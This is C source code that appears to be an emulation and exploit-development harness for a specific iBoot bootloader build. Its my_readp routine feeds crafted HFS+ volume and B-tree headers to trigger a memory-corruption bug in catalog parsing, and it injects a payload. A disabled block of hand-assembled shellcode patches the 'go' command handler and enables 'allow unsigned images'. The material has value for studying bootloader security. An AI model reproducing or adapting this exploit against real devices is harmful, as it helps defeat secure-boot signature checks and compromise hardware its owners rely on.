#define IMAGE_NAME              "iBoot.n94ap.10B329.dec"
#define IMAGE_START             0x9FF00000
#define IMAGE_END               0x9FF51454
#define IMAGE_SIZE              (IMAGE_END - IMAGE_START)
#define IMAGE_HEAP_SIZE         0xA5BAC
#define IMAGE_BSS_START         0x9FF42840
#define IMAGE_TEXT_END          0x9FF42000 /* XXX this is a lie */
#define IMAGE_STACK_SIZE        0x1000
#define IMAGE_LOADADDR          0x80000000
#define IMAGE_HUGECHUNK         0x3000000

#define breakpoint1_ADDR        (0x190E4 + 1) /* ResolvePathToCatalogEntry */ 

#define wait_for_event_ADDR     (0x00814) /* actually it will just get into a loop */
#define hugechunk_ADDR          (0x00CC2 + 1)
#define gpio_pin_state_ADDR     (0x03024 + 1)
#define gpio_set_state_ADDR     (0x03044 + 1)
#define get_timer_us_ADDR       (0x017B8 + 1)
#define reset_cpu_ADDR          (0x0180C + 1)
#define readp_ADDR              (0x19E68 + 1)
#define get_mem_size_ADDR       (0x1EE94 + 1)
#define putchar_ADDR            (0x32ED0 + 1)
#define adjust_stack_ADDR       (0x1E5A4 + 1)
#define adjust_environ_ADDR     (0x1EA90 + 1)
#define disable_interrupts_ADDR (0x33B60 + 1)
#define cache_stuff_ADDR        (0x21BD0 + 1)
#define wtf_ADDR                (0x016C8 + 1)

#define iboot_warmup_ADDR       (0x00110)
#define iboot_start_ADDR        (0x00BE4 + 1)
#define main_task_ADDR          (0x00C50 + 1)
#define panic_ADDR              (0x1FF9C + 1)
#define system_init_ADDR        (0x20088 + 1)
#define task_create_ADDR        (0x206AC + 1)
#define task_start_ADDR         (0x20820 + 1)
#define task_exit_ADDR          (0x20864 + 1)
#define printf_ADDR             (0x326E4 + 1)
#define malloc_ADDR             (0x19E84 + 1)
#define free_ADDR               (0x19F34 + 1)
#define create_envvar_ADDR      (0x186AC + 1)
#define bcopy_ADDR              (0x331BC)
#define decompress_lzss_ADDR    (0x24C38 + 1)


void NAKED
my_breakpoint1(void)
{
#ifdef __arm__
    __asm volatile (
        /* debug */
        BCALL(my_breakpoint1_helper)
        /* replacement insn */
        "ldrb r0, [r6], #0x1;"
        /* return */
        "bx lr;"
    );
#endif /* __arm__ */
}

void
my_adjust_stack(void)
{
#if 0
    CALL(malloc)(1920 - 64);
#elif 0
    int i;
    for (i = 0; i < 29; i++) {
        CALL(malloc)(32);
    }
#else
    void *ptr;
    ptr = CALL(malloc)(1920 - 64);
    CALL(free)(ptr);
    CALL(malloc)(960 - 32);
    CALL(malloc)(960 - 64);
#endif
}


void
my_adjust_environ(void)
{
#if 1
    CALL(create_envvar)("boot-path", "/a/b/c/d/e/f/g/h/i/j/k/l/m/n/o/p/q/r/s/t/u/v/w/x/y/z/0/1/2/3/4/5/6/7/8/9/A/B/C/D/E/F/G/H/I/J/K/L/disk.dmg", 0);
#endif
}


void
suck_sid(void)
{
    fprintf(stderr, "suck sid\n");
    dumpfile("DUMP2");
}


int
my_readp(void *ih, void *buffer, long long offset, int length)
{
#define TREEDEPTH 1
#define TRYFIRST 0
#define TRYLAST 0
    long long off;
    eprintf("%s(%p, %p, 0x%llx, %d)\n", __FUNCTION__, ih, buffer, offset, length);
#if TRYLAST
    if (buffer == (void *)IMAGE_LOADADDR) {
        return length;
    }
#endif
    off = lseek(rfd, offset, SEEK_SET);
    assert(off == offset);
    length = read(rfd, buffer, length);
#if TREEDEPTH || TRYFIRST || TRYLAST
#define NODE_SIZE (0x400)
#define TOTAL_NODES (0xFFF)
#define ROOT_NODE (0xFFFFFF / NODE_SIZE - 1)
#define EXTENT_SIZE ((unsigned long long)NODE_SIZE * (unsigned long long)TOTAL_NODES)
if (1) {
    /* XXX stack recursion eats 206 bytes, watch out for 0x54940 + 0x18 = 0x54958 */
    static int seq = 0;
    switch (seq) {
        case 0:
            PUT_QWORD_BE(buffer, 0x110, 512ULL * 0x7FFFFFULL);  /* HFSPlusVolumeHeader::catalogFile.logicalSize */
            PUT_QWORD_BE(buffer,  0xc0, EXTENT_SIZE);           /* HFSPlusVolumeHeader::extentsFile.logicalSize */
            break;
        case 1:
            memset(buffer, 'E', length);
#if TREEDEPTH
            PUT_WORD_BE(buffer, 14, 3);                         /* BTHeaderRec::treeDepth */
#elif TRYLAST
            PUT_WORD_BE(buffer, 14, 2);                         /* BTHeaderRec::treeDepth */
#endif
            PUT_WORD_BE(buffer, 32, 512);                       /* BTHeaderRec::nodeSize */
            PUT_DWORD_BE(buffer, 36, 0x7FFFFF);                 /* BTHeaderRec::totalNodes */
#if TRYFIRST
            PUT_DWORD_BE(buffer, 16, (0xFFFFFF / 512 - 1));     /* BTHeaderRec::rootNode (trigger) */
#else
            PUT_DWORD_BE(buffer, 16, 3);                        /* BTHeaderRec::rootNode */
#endif
            memcpy((char *)buffer + 40, nettoyeur, (nettoyeur_sz < 216) ? nettoyeur_sz : 216);
            break;
        case 2:
            memset(buffer, 'F', length);
            if (nettoyeur_sz > 216) memcpy(buffer, nettoyeur + 216, nettoyeur_sz - 216);
            PUT_WORD_BE(buffer, 32, NODE_SIZE);                 /* BTHeaderRec::nodeSize */
            PUT_DWORD_BE(buffer, 36, TOTAL_NODES);              /* BTHeaderRec::totalNodes */
            PUT_DWORD_BE(buffer, 16, 0x500);                    /* BTHeaderRec::rootNode (must be big, but LSB must be zero) */
            //PUT_WORD_LE(buffer, 20, 0);                         /* must be zero (see above) */
            PUT_WORD_LE(buffer, 14, 0);                         /* must be zero, to allow r9 to grow */
            //PUT_DWORD_LE(buffer, 46, (uintptr_t)image + 0x45BF0);                       /* *r4 = r10 */
            //PUT_DWORD_LE(buffer, 0x45BF0 + 4 - 0x45BA4, (NODE_SIZE + 0x20) >> 5);       /* *(r0 + 4) = r1 */
            //PUT_DWORD_LE(buffer, 0x45BF0 + 0x20 - 0x45BA4, (uintptr_t)image + 0x45C19); /* r2 (code exec) */
            //PUT_DWORD_LE(buffer, 0x45BF0 + 0x24 - 0x45BA4, (uintptr_t)image + 0x45CB0); /* r3 -> lr */
#if 0
            PUT_WORD_LE(buffer, 0x46D48 + 0 - 0x45BA4, INSNT_ILLEGAL);
#elif 0
            PUT_DWORD_LE(buffer, 0x46D48 +   0 - 0x45BA4, INSNW_LDR_SP_PC80);
            PUT_DWORD_LE(buffer, 0x46D48 +   4 - 0x45BA4, make_bl(0, 0x46D48 +  4, disable_interrupts_ADDR - 1));
            PUT_WORD_LE(buffer,  0x46D48 +   8 - 0x45BA4, INSNT_LDR_R_PC(4, 76));
            PUT_WORD_LE(buffer,  0x46D48 +  10 - 0x45BA4, INSNT_LDR_R_PC(0, 80));
            PUT_WORD_LE(buffer,  0x46D48 +  12 - 0x45BA4, INSNT_MOV_R_R(1, 4));
            PUT_WORD_LE(buffer,  0x46D48 +  14 - 0x45BA4, INSNT_LDR_R_PC(2, 80));
            PUT_DWORD_LE(buffer, 0x46D48 +  16 - 0x45BA4, make_bl(1, 0x46D48 + 16, bcopy_ADDR));
            PUT_DWORD_LE(buffer, 0x46D48 +  20 - 0x45BA4, INSNW_MOV_R1_2400);
            PUT_DWORD_LE(buffer, 0x46D48 +  24 - 0x45BA4, INSNW_STRH_R1_R4_E2C);
            PUT_WORD_LE(buffer,  0x46D48 +  28 - 0x45BA4, INSNT_LDR_R_PC(0, 68));
            PUT_DWORD_LE(buffer, 0x46D48 +  30 - 0x45BA4, INSNW_MOV_R1_80000000);
            PUT_WORD_LE(buffer,  0x46D48 +  34 - 0x45BA4, INSNT_B_PC4);
            PUT_WORD_LE(buffer,  0x46D48 +  42 - 0x45BA4, INSNT_STR_R1_R4_R0);
            PUT_WORD_LE(buffer,  0x46D48 +  44 - 0x45BA4, INSNT_LDR_R_PC(0, 56));
            PUT_WORD_LE(buffer,  0x46D48 +  46 - 0x45BA4, INSNT_LDR_R_PC(1, 60));
            PUT_WORD_LE(buffer,  0x46D48 +  48 - 0x45BA4, INSNT_STR_R1_R4_R0);
            PUT_DWORD_LE(buffer, 0x46D48 +  50 - 0x45BA4, make_bl(0, 0x46D48 + 50, 0x206A0));
            PUT_WORD_LE(buffer,  0x46D48 +  54 - 0x45BA4, INSNT_MOV_R_I(1, 0));
            PUT_WORD_LE(buffer,  0x46D48 +  56 - 0x45BA4, INSNT_STR_R1_R0_68);
            PUT_WORD_LE(buffer,  0x46D48 +  58 - 0x45BA4, INSNT_LDR_R_PC(0, 52));
            PUT_WORD_LE(buffer,  0x46D48 +  60 - 0x45BA4, INSNT_MOV_R_I(1, 0xFC));
            PUT_WORD_LE(buffer,  0x46D48 +  62 - 0x45BA4, INSNT_LDR_R_PC(2, 52));
            PUT_WORD_LE(buffer,  0x46D48 +  64 - 0x45BA4, INSNT_MOV_R_I(3, nettoyeur_sz));
            PUT_WORD_LE(buffer,  0x46D48 +  66 - 0x45BA4, INSNT_MOV_R_R(5, 0));
            PUT_DWORD_LE(buffer, 0x46D48 +  68 - 0x45BA4, make_bl(0, 0x46D48 + 68, decompress_lzss_ADDR - 1));
            PUT_WORD_LE(buffer,  0x46D48 +  72 - 0x45BA4, INSNT_LDR_R_PC(0, 44));
            PUT_WORD_LE(buffer,  0x46D48 +  74 - 0x45BA4, INSNT_BLX_R(0));
            PUT_DWORD_LE(buffer, 0x46D48 +  76 - 0x45BA4, make_bl(0, 0x46D48 + 76, cache_stuff_ADDR - 1));
            PUT_WORD_LE(buffer,  0x46D48 +  80 - 0x45BA4, INSNT_BLX_R(5));
            PUT_WORD_LE(buffer,  0x46D48 +  82 - 0x45BA4, INSNT_BX_R(4));
            PUT_DWORD_LE(buffer, 0x46D48 +  84 - 0x45BA4, (uintptr_t)image + IMAGE_SIZE + IMAGE_HEAP_SIZE + IMAGE_STACK_SIZE);
            PUT_DWORD_LE(buffer, 0x46D48 +  88 - 0x45BA4, (uintptr_t)image /* 0x84000000 */);
            PUT_DWORD_LE(buffer, 0x46D48 +  92 - 0x45BA4, (uintptr_t)image /* 0x9ff00000 */);
            PUT_DWORD_LE(buffer, 0x46D48 +  96 - 0x45BA4, IMAGE_BSS_START - IMAGE_START);
            PUT_DWORD_LE(buffer, 0x46D48 + 100 - 0x45BA4, 0x414E8 /* go command handler */);
            PUT_DWORD_LE(buffer, 0x46D48 + 104 - 0x45BA4, 0x1A334 /* allow unsigned images */);
            PUT_DWORD_LE(buffer, 0x46D48 + 108 - 0x45BA4, INSN2_MOV_R0_0__STR_R0_R3 /* allow unsigned images */);
            PUT_DWORD_LE(buffer, 0x46D48 + 112 - 0x45BA4, (uintptr_t)image + 0x47000 /* nettoyeur uncompressed */);
            PUT_DWORD_LE(buffer, 0x46D48 + 116 - 0x45BA4, (uintptr_t)image + 0x46bfc /* nettoyeur compressed */);
            PUT_DWORD_LE(buffer, 0x46D48 + 120 - 0x45BA4, (uintptr_t)suck_sid /* IMAGE_START + wtf_ADDR */);
#endif
            break;
#if TREEDEPTH
        default: {
            static long long oldpos = 0;
            if ((seq % 3) == 0) {
                ((unsigned char *)buffer)[9]++;                                         /* BTNodeDescriptor::height */
                ((unsigned char *)buffer)[8] = -(((unsigned char *)buffer)[9] == 1);    /* BTNodeDescriptor::kind */
                oldpos = offset;
            } else if (oldpos) {
                lseek(rfd, oldpos, SEEK_SET);
                read(rfd, buffer, length);
                oldpos = 0;
#if 0
                if (seq == 1 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 32, 0x10000);
                    break;
                }
#elif 0 
                if (seq == 2 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 44, 0x10000);
                    break;
                }
#elif 0 
                if (seq == 3 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 44, 0x10000);
                    break;
                }
#elif 1 
                if (seq == 4 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 56, 0x10000);
                    break;
                }
#elif 0 /* wfe */
                if (seq == 5 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 56, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 6 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 68, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 7 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 68, 0x10000);
                    break;
                }
#elif 1 
                if (seq == 8 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 80, 0x10000);
                    break;
                }
#elif 1 
                if (seq == 9 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 80, 0x10000);
                    break;
                }
#elif 1
                if (seq == 10 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 92, 0x10000);
                    break;
                }
#elif 1 
                if (seq == 11 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 92, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 12 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 104, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 13 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 104, 0x10000);
                    break;
                }
#elif 0 /* wfe */
                if (seq == 14 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 116, 0x10000);
                    break;
                }
#elif 1
                if (seq == 15 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 116, 0x10000);
                    break;
                }
#elif 1 
                if (seq == 16 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 128, 0x10000);
                    break;
                }
#elif 1
                if (seq == 17 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 128, 0x10000);
                    break;
                }
#elif 1
                if (seq == 18 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 140, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 19 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 140, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 20 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 152, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 21 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 152, 0x10000);
                    break;
                }
#elif 1
                if (seq == 22 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 164, 0x10000);
                    break;
                }
#elif 1
                if (seq == 23 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 164, 0x10000);
                    break;
                }
#elif 1
                if (seq == 24 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 176, 0x10000);
                    break;
                }
#elif 1
                if (seq == 25 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 176, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 26 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 188, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 27 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 188, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 28 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 200, 0x10000);
                    break;
                }
#elif 1
                if (seq == 29 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 200, 0x10000);
                    break;
                }
#elif 1
                if (seq == 30 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 212, 0x10000);
                    break;
                }
#elif 1
                if (seq == 31 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 212, 0x10000);
                    break;
                }
#elif 1
                if (seq == 32 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 224, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 33 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 224, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 34 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 236, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 35 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 236, 0x10000);
                    break;
                }
#elif 1
                if (seq == 36 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 248, 0x10000);
                    break;
                }
#elif 1
                if (seq == 37 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 248, 0x10000);
                    break;
                }
#elif 1
                if (seq == 38 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 260, 0x10000);
                    break;
                }
#elif 1
                if (seq == 39 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 260, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 40 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 272, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 41 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 272, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 42 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 284, 0x10000);
                    break;
                }
#elif 1
                if (seq == 43 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 284, 0x10000);
                    break;
                }
#elif 1
                if (seq == 44 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 296, 0x10000);
                    break;
                }
#elif 1
                if (seq == 45 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 296, 0x10000);
                    break;
                }
#elif 1
                if (seq == 46 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 308, 0x10000);
                    break;
                }
#elif 0 /*wfe*/
                if (seq == 47 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 308, 0x10000);
                    break;
                }
#elif 0 /*wfe, cannot make more root nodes.*/
                if (seq == 48 * 3 + 1) {
                    PUT_DWORD_BE(buffer, 320, 0x10000);
                    break;
                }
#endif
            }
        }
#endif /* TREEDEPTH */
    }
#if TRYLAST
    if (seq == 2 + (19 * 2) * (2 + TREEDEPTH)) { /*I never used it though*/
        PUT_DWORD_BE(buffer, 0xa6, 1);
    }
#endif /* TRYLAST */
if (seq < 3) {
    int ofd;
    char tmp[256];
    sprintf(tmp, "BLOCK_%llx_%d", offset, seq);
    ofd = creat(tmp, 0644);
    if (ofd >= 0) {
        write(ofd, buffer, length);
        close(ofd);
    }
}
    seq++;
}
#endif
    return length;
}


void
check_irq_count(void)
{
    eprintf("irq_disable_count = 0x%x\n", *(unsigned int *)(image + 0x54940 + 0x18));
}


void
my_cache_stuff(void)
{
#ifdef __APPLE__
    sys_icache_invalidate(image, IMAGE_SIZE + IMAGE_HEAP_SIZE);
#endif
}


#if USE_SIGNAL
#ifdef __arm__
int
dispatch_SEGV(void *si_addr, _STRUCT_ARM_THREAD_STATE *tctx)
{
    struct mmreg {
        unsigned long mmaddr;
        unsigned int pc;
        int reg;
        int val;
        int next;
    };

    static const struct mmreg mmregs[] = {
        /* end-of-table */
        { 0xFFFFFFFF, 0x00000, 0, 0, 0 },
    };

    const struct mmreg *m;

    if (si_addr == 0) {
        if (tctx->__pc == (uintptr_t)(image + 0x204CE)) {
            /* idle task crap (read from *0) */
            tctx->__r[0] = *(uint32_t *)(image);
            tctx->__pc += 2;
            return 0;
        }
        if (tctx->__pc == (uintptr_t)(image + 0x20724)) {
            tctx->__r[1] = *(uint32_t *)(image);
            tctx->__pc += 2;
            return 0;
        }
    }

    for (m = mmregs; m->mmaddr != 0xFFFFFFFF; m++) {
        if (si_addr == (void *)m->mmaddr && tctx->__pc == (uintptr_t)(image + m->pc)) {
            int reg = m->reg;
            int val = m->val;
            if (reg >= 0) {
                tctx->__r[reg] = val;
            }
            tctx->__pc += m->next;
            return 0;
        }
    }

    return -1;
}

int
dispatch(int signum, void *si_addr, _STRUCT_ARM_THREAD_STATE *tctx)
{
#if USE_SIGNAL > 1
    if (signum == ILLNO) {
        if ((tctx->__cpsr & 0x20) == 0 && *(uint32_t *)si_addr == INSNA_ILLEGAL) {
            /* ARM handlers: tctx->__pc += 4; */
            uintptr_t addr = (unsigned char *)si_addr - image;
            switch (addr) {
                case wait_for_event_ADDR:
                    my_wait_for_event();
            }
        } else if ((tctx->__cpsr & 0x20) != 0 && *(uint16_t *)si_addr == INSNT_ILLEGAL) {
            /* Thumb handlers: tctx->__pc += 2; */
            uintptr_t addr = (unsigned char *)si_addr - image + 1;
            switch (addr) {
                case cache_stuff_ADDR:
                    my_cache_stuff();
                    tctx->__pc = tctx->__lr;
                    return 0;
                case hugechunk_ADDR:
                    tctx->__r[0] = (uint32_t)gethuge();
                    tctx->__pc += 4;
                    return 0;
                case gpio_pin_state_ADDR:
                    tctx->__r[0] = my_gpio_pin_state(tctx->__r[0]);
                    tctx->__pc = tctx->__lr;
                    return 0;
                case gpio_set_state_ADDR:
                    my_gpio_set_state(tctx->__r[0], tctx->__r[1]);
                    tctx->__pc = tctx->__lr;
                    return 0;
                case get_timer_us_ADDR:
                    *(uint64_t *)(&tctx->__r[0]) = my_get_timer_us();
                    tctx->__pc = tctx->__lr;
                    return 0;
                case reset_cpu_ADDR:
                    my_reset_cpu();
                case readp_ADDR:
                    tctx->__r[0] = my_readp((void *)tctx->__r[0], (void *)tctx->__r[1], *(uint64_t *)(&tctx->__r[2]), *(uint32_t *)tctx->__sp);
                    tctx->__pc = tctx->__lr;
                    return 0;
                case get_mem_size_ADDR:
                    tctx->__r[0] = my_get_mem_size();
                    tctx->__pc = tctx->__lr;
                    return 0;
                case putchar_ADDR:
                    putchar(tctx->__r[0]);
                    tctx->__pc = tctx->__lr;
                    return 0;
                case adjust_stack_ADDR:
                    my_adjust_stack();
                    tctx->__pc = tctx->__lr;
                    return 0;
                case adjust_environ_ADDR:
                    my_adjust_environ();
                    tctx->__pc = tctx->__lr;
                    return 0;
                case breakpoint1_ADDR:
                    my_breakpoint1_helper(tctx->__r[0], tctx->__r[1], tctx->__r[2], tctx->__r[3], tctx->__sp, tctx->__lr);
                    tctx->__r[0] = *(unsigned char *)tctx->__r[6]; /* XXX Why two breakpoints? */
		            tctx->__r[6] += 1;
		            tctx->__pc += 4;
		    return 0;
            }
        }
    }
#endif /* USE_SIGNAL > 1 */
    if (signum == SIGSEGV) {
        return dispatch_SEGV(si_addr, tctx);
    }
    return -1;
}
#endif /* __arm__ */
#endif /* USE_SIGNAL */


void
patch_image(unsigned char *image)
{
    /* jump directly to warmup */
    *image = (iboot_warmup_ADDR - 8) / 4;
    /* heap hardcoded offset */
    *(uint32_t *)(image + 0x20094) = INSN2_LDR_R1_PC__B_PLUS4;
    *(void **)(image + 0x20098) = XLAT(IMAGE_END + IMAGE_HEAP_SIZE);
    /* clean data cache */
    *(uint32_t *)(image + 0x217C4) = INSNA_RETURN;
#if !USE_SIGNAL
    /* idle task crap (read from *0) */
    *(uint16_t *)(image + 0x204CE) = INSNT_NOP;
    *(uint16_t *)(image + 0x20724) = INSNT_MOV_R_R(1, 0);
#endif /* !USE_SIGNAL */
    /* timer 2 */
    *(uint32_t *)(image + 0x1F888) = INSN2_RETURN_0;
    /* task switch FPU */
    *(uint32_t *)(image + 0x21C04) = INSNA_MOV_R2_0;
    *(uint32_t *)(image + 0x21C34) = INSNA_MOV_R2_0;
    /* bzero during mmu_init */
    *(uint32_t *)(image + 0x20D3C) = INSN2_NOP__NOP;
    /* nop some calls during iboot_start */
    *(uint32_t *)(image + 0x00BEA) = INSN2_NOP__NOP;
#if 0 /* adjust_stack */
    *(uint32_t *)(image + 0x00BF2) = INSN2_NOP__NOP;
#endif

    /* nop spi stuff */
#if 0 /* adjust_environ */
    *(uint32_t *)(image + 0xCCE) = INSN2_NOP__NOP;
#endif
    /* FPEXC triggered by nvram_save() */
    *(uint32_t *)(image + 0x498) = INSNA_NOP;
    *(uint32_t *)(image + 0x490) = INSNA_NOP;

    /* pretend we have nand device? */
    *(uint32_t *)(image + 0xA88) = INSN2_MOV_R0_1__MOV_R0_1;
    *(uint32_t *)(image + 0x19AB6) = INSN2_MOV_R0_1__MOV_R0_1;

    /* make main_task show SP */
    *(uint16_t *)(image + 0xD98) = INSNT_MOV_R_R(1, 13);
    *(uint8_t *)(image + 0x33F3C) = 'x';
    /* show task structure */
    *(void **)(image + 0xFA0) = image + 0x42510;
    *(uint8_t *)(image + 0x33F28) = 'x';

    /* nop some more hw */
    *(uint32_t *)(image + 0x0C360) = make_bl(0, 0xC360, 0xC448); /* return 0xffffffff */
    *(uint32_t *)(image + 0x0C476) = make_bl(0, 0xC476, 0xC51E); /* return 0xffffffff */
    *(uint32_t *)(image + 0x016F0) = INSN2_RETURN_0;
    *(uint32_t *)(image + 0x02740) = INSN2_RETURN_0;
    *(uint32_t *)(image + 0x00D64) = INSN2_NOP__NOP;
    *(uint16_t *)(image + 0x0C94C) = INSNT_NOP; /* XXX loop */

    *(uint16_t *)(image + 0x1FA42) = INSNT_NOP;
    *(uint32_t *)(image + 0x1CC50) = INSN2_RETURN_0;

    *(uint32_t *)(image + 0x1ECC0) = INSN2_RETURN_0;
    *(uint32_t *)(image + 0x1EF0E) = INSN2_RETURN_0;
    *(uint32_t *)(image + 0x1EF2E) = INSN2_RETURN_0;
    *(uint32_t *)(image + 0x1EF68) = INSN2_RETURN_0;
    *(uint32_t *)(image + 0x1EF80) = INSN2_RETURN_21;
    *(uint32_t *)(image + 0x1EF98) = INSN2_RETURN_0;
}


void
patch_nettoyeur(unsigned char *nettoyeur)
{
    *(void **)(nettoyeur + 0xE0) = image + *(uint32_t *)(nettoyeur + 0xE0) - (IMAGE_LOADADDR + 0x4000000);
    *(void **)(nettoyeur + 0xE4) = image + *(uint32_t *)(nettoyeur + 0xE4) - (IMAGE_LOADADDR + 0x4000000);
    *(void **)(nettoyeur + 0xE8) = XLAT(*(uint32_t *)(nettoyeur + 0xE8));
}
